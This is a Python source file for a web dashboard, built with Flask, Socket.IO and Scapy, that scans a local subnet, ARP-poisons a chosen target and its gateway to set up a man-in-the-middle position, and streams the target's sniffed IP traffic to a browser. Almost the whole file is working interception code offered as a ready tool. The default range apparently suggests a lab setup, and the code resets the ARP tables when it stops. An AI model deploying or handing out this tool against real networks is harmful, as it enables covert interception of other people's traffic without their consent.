import threading
import time
from flask import Flask, render_template
from flask_socketio import SocketIO
from scapy.all import ARP, Ether, srp, send, getmacbyip, sniff, IP

app = Flask(__name__)
# 'eventlet' is the best async mode for real-time packet streaming
socketio = SocketIO(app, async_mode='eventlet', cors_allowed_origins="*")

# State Management
running = False
target_ip = ""
gateway_ip = ""

def system_log(msg, type="INFO"):
    """Pushes system status messages to the UI log"""
    socketio.emit('new_packet', {
        'src': 'SYS', 
        'summary': f">>> {msg}", 
        'time': time.strftime('%H:%M:%S')
    })

# --- PART 1: NETWORK SCANNER ---
@socketio.on('scan_network')
def handle_scan(data):
    network_range = data.get('range', '10.0.2.0/24')
    system_log(f"Scanning subnet: {network_range}...")
    try:
        # ARP Broadcast to find active MAC addresses
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=network_range), timeout=2, verbose=False)
        clients = [{"ip": rc.psrc, "mac": rc.hwsrc} for sn, rc in ans]
        socketio.emit('scan_results', clients)
        system_log(f"Scan complete. Found {len(clients)} active hosts.")
    except Exception as e:
        system_log(f"Scan failed: {str(e)}")

# --- PART 2: PACKET SNIFFER ---
def packet_callback(packet):
    global running, target_ip
    if running and packet.haslayer(IP):
        # Only log packets involving our target
        if packet[IP].src == target_ip or packet[IP].dst == target_ip:
            socketio.emit('new_packet', {
                'src': packet[IP].src,
                'summary': f"{packet.summary()[:75]}",
                'time': time.strftime('%H:%M:%S')
            })

def start_sniffer():
    print("[*] Sniffer Thread Started")
    sniff(prn=packet_callback, store=0, filter="ip")

# --- PART 3: ARP SPOOFER ---
def spoof_loop(t_ip, g_ip):
    global running
    try:
        t_mac = getmacbyip(t_ip)
        g_mac = getmacbyip(g_ip)
        
        if not t_mac or not g_mac:
            system_log("CRITICAL: Failed to resolve MAC addresses.")
            running = False
            return

        system_log(f"ATTACK ACTIVE: MitM established between {t_ip} and {g_ip}")
        while running:
            # op=2 is an ARP Reply (The Spoof)
            send(ARP(op=2, pdst=t_ip, hwdst=t_mac, psrc=g_ip), verbose=False)
            send(ARP(op=2, pdst=g_ip, hwdst=g_mac, psrc=t_ip), verbose=False)
            time.sleep(2) # Send periodically to maintain poison
            
        # RESTORE: Send correct ARP packets to fix the network cache
        send(ARP(op=2, pdst=t_ip, hwdst=t_mac, psrc=g_ip, hwsrc=g_mac), count=5, verbose=False)
        send(ARP(op=2, pdst=g_ip, hwdst=g_mac, psrc=t_ip, hwsrc=t_mac), count=5, verbose=False)
        system_log("RESTORATION: Network ARP tables reset to normal.")
        
    except Exception as e:
        system_log(f"SPOOF ERROR: {str(e)}")
        running = False

@socketio.on('toggle_spoof')
def handle_toggle(data):
    global running, target_ip, gateway_ip
    if data['status'] == 'start':
        if not running:
            target_ip = data['target']
            gateway_ip = data['gateway']
            running = True
            threading.Thread(target=spoof_loop, args=(target_ip, gateway_ip), daemon=True).start()
    else:
        running = False

@app.route('/')
def index():
    return render_template('index.html')

if __name__ == '__main__':
    # Start Sniffer in background
    threading.Thread(target=start_sniffer, daemon=True).start()
    print("[*] Dashboard running at http://127.0.0.1:5000")
    socketio.run(app, host='0.0.0.0', port=5000, debug=False)
